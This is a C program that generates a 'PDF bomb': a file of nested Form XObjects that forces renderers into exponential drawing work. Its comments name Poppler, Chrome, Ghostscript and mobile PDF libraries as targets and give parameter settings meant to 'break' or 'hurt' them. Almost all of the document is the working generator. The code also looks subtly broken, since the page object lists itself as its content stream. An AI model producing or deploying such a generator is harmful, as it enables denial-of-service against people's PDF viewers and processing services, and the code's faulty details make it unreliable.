*
 * pdfbomb.c — generate a PDF that makes renderers chew forever.
 *
 * Build: gcc -O2 -o pdfbomb pdfbomb.c
 * Run: ./pdfbomb bomb.pdf [depth] [fanout] [leafops]
 *
 * Defaults: depth=6 fanout=8 leafops=64
 * -> paint ops ~ 8^6 * 64 = ~16.7M vector ops per page, and every
 * level multiplies. Bump depth/fanout to break weaker systems.
 *
 * Mechanism: chain of Form XObjects. Level N's content stream invokes
 * level N-1 `fanout` times via /Do. Leaf holds `leafops` real ops.
 * A parser must fully expand the chain to finish rendering.
 *
 * NOTE: not all viewers are equally vulnerable. Poppler/Chrome are
 * fairly robust; raise depth to ~10+ and fanout to 12-16 to hurt them.
 * Ghostscript and many mobile/embedded PDF libs fall over much sooner.
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static void die(const char *m) { perror(m); exit(1); }

int main(int argc, char **argv)
{
    const char *outpath = argc > 1 ? argv[1] : "bomb.pdf";
    int depth = argc > 2 ? atoi(argv[2]) : 6;
    int fanout = argc > 3 ? atoi(argv[3]) : 8;
    int leafops = argc > 4 ? atoi(argv[4]) : 64;

    if (depth < 1 || depth > 20 || fanout < 1 || fanout > 64 || leafops < 1) {
        fprintf(stderr, "usage: %s out.pdf [depth 1-20] [fanout 1-64] [leafops>=1]\n",
                argv[0]);
        return 1;
    }

    FILE *f = fopen(outpath, "wb");
    if (!f) die("fopen");

    /* object numbering plan:
     * 1 Catalog
     * 2 Pages
     * 3 Page
     * 4..4+depth-1 Form XObjects (level i -> obj 4+i)
     * last leaf stream (real ops)
     * We assemble into memory to compute the xref offset.
     */

    int nform = depth; /* form objects */
    int obj_leaf = 4 + nform; /* leaf object id */
    int obj_count = obj_leaf; /* highest id in use */
    size_t cap = 1 << 20, len = 0;
    char *buf = malloc(cap);
    if (!buf) die("malloc");

    #define APPEND(...) do { \
        int _n = snprintf(NULL, 0, __VA_ARGS__); \
        while (len + _n + 1 > cap) { cap *= 2; buf = realloc(buf, cap); if (!buf) die("realloc"); } \
        len += snprintf(buf + len, cap - len, __VA_ARGS__); \
    } while (0)

    /* header + catalog */
    APPEND("%%PDF-1.7\n%%\xE2\xE3\xCF\xD3\n");
    APPEND("1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n");

    /* page tree with a single page that references the top form */
    APPEND("2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n");
    APPEND("3 0 obj\n<< /Type /Page /Parent 2 0 R "
           "/MediaBox [0 0 612 792] /Resources << "
           "/XObject << /X0 %d 0 R >> >> /Contents 3 0 R >>\nendobj\n",
           4); /* top form is obj 4 */

    /* form XObjects. level i (0-based) -> obj 4+i.
     * object 4+i invokes object 4+i+1 (deeper) fanout times;
     * the deepest form invokes the leaf object.
     */
    for (int i = 0; i < nform; i++) {
        int id = 4 + i;
        int next = (i == nform - 1) ? obj_leaf : (id + 1);
        char *body = malloc(1 << 16);
        if (!body) die("malloc");
        size_t bl = 0;
        bl += sprintf(body + bl, "q\n");
        for (int k = 0; k < fanout; k++) {
            /* scale each copy slightly so they don't perfectly overlap
             * (some renderers optimize identical stacked draws) */
            bl += sprintf(body + bl, "q 1 0 0 1 %d %d cm /Fm Do Q\n",
                          (k * 3) % 600, (k * 7) % 700);
        }
        bl += sprintf(body + bl, "Q\n");

        /* resource dict for this form */
        APPEND("%d 0 obj\n<< /Type /XObject /Subtype /Form "
               "/BBox [0 0 612 792] /Resources << /XObject << /Fm %d 0 R >> >> "
               "/Length %zu >>\nstream\n", id, next, bl);
        memcpy(buf + len, body, bl); len += bl;
        APPEND("endstream\nendobj\n");
        free(body);
    }

    /* leaf stream: real drawing ops */
    {
        char *body = malloc((size_t)leafops * 64 + 64);
        if (!body) die("malloc");
        size_t bl = 0;
        for (int k = 0; k < leafops; k++) {
            bl += sprintf(body + bl,
                "q %d %d 40 40 re f Q\n",
                (k * 11) % 560, (k * 13) % 740);
        }
        APPEND("%d 0 obj\n<< /Length %zu >>\nstream\n", obj_leaf, bl);
        memcpy(buf + len, body, bl); len += bl;
        APPEND("endstream\nendobj\n");
        free(body);
    }

    /* xref + trailer */
    size_t xref_off = len;
    APPEND("xref\n0 %d\n", obj_count + 1);
    APPEND("0000000000 65535 f \n");
    for (int id = 1; id <= obj_count; id++) {
        /* find offset of "N 0 obj" */
        char key[32];
        snprintf(key, sizeof key, "\n%d 0 obj", id);
        char *p = strstr(buf, key);
        size_t off = (p ? (size_t)(p - buf + 1) : 0);
        APPEND("%010zu 00000 n \n", off);
    }
    APPEND("trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%zu\n%%%%EOF\n",
           obj_count + 1, xref_off);

    if (fwrite(buf, 1, len, f) != len) die("fwrite");
    fclose(f);
    free(buf);

    /* report workload */
    double ops = 1.0;
    for (int i = 0; i < depth; i++) ops *= fanout;
    ops *= leafops;
    fprintf(stderr, "wrote %s (depth=%d fanout=%d leafops=%d)\n"
                    "approx leaf paint ops to fully render: %.3g\n",
            outpath, depth, fanout, leafops, ops);
    return 0;
}